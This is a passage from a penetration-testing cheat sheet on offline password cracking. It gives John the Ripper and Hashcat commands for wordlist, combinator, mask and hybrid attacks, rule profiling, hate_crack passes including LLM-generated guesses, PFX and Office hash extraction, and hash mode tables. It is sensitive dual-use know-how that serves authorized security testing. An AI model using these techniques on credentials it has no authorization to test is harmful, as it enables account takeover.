# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## Tools

**Hash examples:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### Wordlists

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Wordlist Generation Tools**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Advanced keyboard-walk generator with configurable base chars, keymap and routes.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### John mutation

Read _**/etc/john/john.conf**_ and configure it

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Hashcat attacks

- **Wordlist attack** (`-a 0`) with rules

**Hashcat** already comes with a **folder containing rules** but you can find [**other interesting rules here**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Explain and profile rule files

Hashcat rules execute opcodes from left to right. This is easy to misread when operations act at position zero: `^e ^h ^t` prepends `e`, then `h`, then `t`, and therefore changes `password` into `thepassword`. Substitutions are case-sensitive byte comparisons, so a rule such as `sa@` is a no-op for an uppercase `A`. Test unfamiliar rules against representative lowercase, uppercase, and mixed-case basewords before spending GPU time on them.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) can show every intermediate candidate and can summarize the opcode distribution of a complete rule file. Static opcode counts reveal whether a file mostly appends, prepends, substitutes, or truncates characters. They do not prove that a rule will crack a password, but they help select a rule set that matches the target population's observed password patterns.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Reduce redundant rules with debug logs

Hashcat debug mode records rule transformations separately from normal status and result output. Mode `4` writes `baseword:rule:candidate`; mode `5` appends the source wordlist. Always set `--debug-file` explicitly. Otherwise Hashcat opens `hashcat.debugfile` in its profile directory, and redirecting stdout captures the console stream rather than these records. Debug files are opened in append mode, so remove or rotate an old file before a new measurement and protect it because it contains plaintext basewords and candidates.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Use `frequency` to find rules applied most often, `basewords` to measure distinct input coverage, and `candidates` to count distinct outputs. Candidate ranking is usually the best starting point for trimming because a frequently applied rule can still collapse many inputs onto duplicate candidates. Copy the highest-value rules into a smaller file, rerun it against the remaining hashes, and compare reports between runs. Mode `5` also shows whether each source wordlist contributes useful basewords; force parsing with `--debug-mode 4` or `--debug-mode 5` when colons in data make automatic detection ambiguous.<sup>[[6]](#references)[[9]](#references)</sup>

- **Wordlist combinator** attack

It's possible to **combine 2 wordlists into 1** with hashcat.\
If list 1 contained the word **"hello"** and the second contained 2 lines with the words **"world"** and **"earth"**. The words `helloworld` and `helloearth` will be generated.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Grammar-driven combinator attacks (encrypted Office example)

A password can be long and contain several character classes while still having a small **effective search space** when it follows a known grammar. For an encrypted Office document obtained during an authorized assessment, `office2john.py` extracts the password-verification record; this enables local guessing without online lockouts, throttling, or MFA. It does not bypass the document encryption.<sup>[[2]](#references)[[5]](#references)</sup>

Strip the filename field that John prepends so Hashcat receives only the verifier:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Select `-m` from the extracted prefix rather than from the file extension. Hashcat maps `$office$*2007*`, `$office$*2010*`, and `$office$*2013*` to modes `9400`, `9500`, and `9600`; legacy `$oldoffice$0/$1` and `$oldoffice$3/$4` records use modes `9700` and `9800`, respectively.<sup>[[3]](#references)</sup>

If intelligence from password reuse, policies, hints, or people familiar with the user reveals a grammar such as `<word><number><optional !><word>`, materialize the independently enumerable prefix as the left dictionary. This example tests numbers `0` through `99`; replace the range and transformations with evidence from the assessment.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat attack mode `1` appends every line of the right dictionary to every line of the left dictionary, so files containing `L` and `R` lines produce `L × R` candidates before any applied rules. The following command is specifically for a legacy `$oldoffice$3/$4` record; change the mode for other Office formats.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

This preprocessing pattern generalizes to other offline-verifiable formats: enumerate only plausible capitalization, dates, separators, digits, or punctuation for one component, then combine it with the remaining component instead of brute-forcing the nominal full length.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Validate `.hcmask` files before a run

A malformed line can be lost among valid masks, so validate the complete file and its estimated keyspace before launching the attack. HashcatRosetta reports the failing line and returns a non-zero status when any mask is invalid, which makes the check suitable for scripts or CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Do not normalize mask files with generic CSV or text parsers. Hashcat supports custom charsets `?1` through `?8`, treats `#` as a comment only when it is the first byte, and removes backslash escapes in one pass before interpreting `?` tokens. Therefore leading whitespace before `#` is mask data, and escaping can change whether a sequence is a literal or a charset token.<sup>[[6]](#references)[[9]](#references)</sup>

- Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`) attack

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Target-trained Hashcat passes with hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orchestrates local Hashcat passes after you have a hash file and know its Hashcat mode. Hashcat itself must be installed separately. Clone with submodules, run `make`, then start an interactive session; the example mode `1000` is NTLM, not a universal default. Existing clones need `git submodule update --init --recursive` before using the PCFG and PRINCE-LING options.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Learn a grammar from recovered plaintexts.** Run an initial dictionary/rule pass, then train `pcfg_cracker` on target-relevant plaintexts. Set `pcfgRuleset` in `config.json` to the trained ruleset and choose PCFG (menu `20`) to stream likely structures into Hashcat, or PRINCE-LING (`21`) to build a grammar-guided PRINCE base list. Bound the two generators with `pcfgMaxCandidates` and `pcfgPrinceLingMaxCandidates`; hate_crack does not train the grammar for you. PCFG learns the probability of structures such as baseword plus digits and symbols, unlike the fixed grammar in the [combinator example](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Mine rules backwards from known passwords.** Spoonman (menu `22`) takes a plaintext corpus, including the current session's nonempty `.out` file, and derives lowercase letter basewords plus Hashcat rules that reconstruct the observed passwords. It ranks rules by the number of corpus passwords they reproduce. Start with the top-50%-coverage tier and expand only if the added keyspace is justified; combine derived basewords with other relevant wordlists when the missing stem, rather than the mutation, limits coverage. Hashcat accepts at most 31 functions per rule and its position alphabet addresses only indices `0`–`35`; Spoonman uses a literal baseword and no-op rule when a password cannot be encoded. Very large corpora can hit its bounded-memory counter cap, so read the reported coverage rather than assuming full reconstruction. See [Hashcat rule behavior](#explain-and-profile-rule-files) before reusing the output independently.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Choose a generator for the evidence available.** OMEN (`13`) trains a character-transition model from a password list and enumerates candidates in probability order, capped by `omenMaxCandidates`. Markov brute force (`15`) can instead build a `.hcstat2` table from the current `.out` cracks or a selected list and test an incremental length range. When target intelligence is prose rather than passwords, N-gram (`16`) feeds a corpus, including gzip input, to `ngramX.bin`; its default group size is three. These are alternatives, not three copies of the same candidate list.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Expand only small, plausible pools.** Permutation (`17`) reorders every character in each input word, so even one eight-character word yields `8!` orderings. Combipow (`19`) emits nonempty subset combinations from a short passphrase word pool; `-s` inserts spaces and the tool rejects more than 63 input lines. Combinator (`6`) can join multiple wordlists with separators via `--sepFill`; ordinary two-list concatenation is covered by the [native Hashcat combinator](#hashcat-attacks) above.<sup>[[13]](#references)[[14]](#references)</sup>

**Budget feedback attacks.** Fingerprint (`5`) iteratively expands newly cracked passwords at increasing fragment lengths, rather than re-expanding the entire corpus each round; its combination keyspace threshold skips an oversized `-a 1` pass. Hybrid (`7`) tries cheaper `?s?d` decorations before broader `?a` prepend/append masks, with `hcatHybridMaxRuntime` bounding the run. This matters because the cost of a hybrid pass is wordlist size multiplied by mask space, so a broad mask against a large list can dwarf the initial passes.<sup>[[13]](#references)[[14]](#references)</sup>

**Generate candidates from recovered passwords with a local LLM.** After an initial pass has produced a nonempty `<hashfile>.out`, hate_crack's LLM attack (main menu `12`, **Cracked passwords** submenu `3`) can infer target-specific basewords, years, suffixes, and casing, then submit new candidates to Hashcat. Small corpora can include recovered plaintexts in the model prompt; larger corpora are summarized into statistics instead. This generalizes observed conventions rather than only replaying the fixed [rules](#explain-and-profile-rule-files) or [masks](#hashcat-attacks) above.<sup>[[13]](#references)[[14]](#references)</sup>

Configure an already-served local Ollama model in hate_crack's `.env`; it does not pull the model automatically. `OLLAMA_NO_CLOUD=true` rejects cloud-tagged models and offsite endpoint addresses. A localhost endpoint alone is insufficient: Ollama can proxy a `-cloud` model remotely, and prompts can contain recovered plaintexts or corpus statistics. This setting still permits private-network endpoints and cannot rule out a transport proxy, so verify the inference path before sending client data.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Compare the candidate yield with cheaper rule, mask, and target-trained passes before allocating a larger budget. The model generates guesses; Hashcat still tests them against the hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### Hashcat modes

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Cracking Linux Hashes - /etc/shadow file

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Cracking Windows Hashes

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Cracking Common Application Hashes

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## References

- [1] [Inside GoBruteforcer: AI-generated server defaults, weak passwords, and crypto-focused campaigns](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Source code for the John the Ripper `office2john.py` converter](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat example hashes and Microsoft Office modes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat combinator attack](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Estate planning of credentials](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta repository](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat debug-file implementation](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat command-line help](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Reading the Rosetta Stone of Password Cracking](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker repository and usage](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN repository and user guide](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman original issue and rule derivation design](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack repository and attack documentation](https://github.com/trustedsec/hate_crack)
- [14] [What's New in hate_crack Since 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack LLM destination policy](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack usage](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack known-plaintext tutorial](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSpray repository and usage](https://github.com/x90skysn3k/brutespray)
- [19] [bruter repository and usage](https://github.com/vflame6/bruter)
- [20] [Cobalt Strike user guide: Starting the Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4j configuration settings: `dbms.security.auth_max_failed_attempts` and `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vault user lockout](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
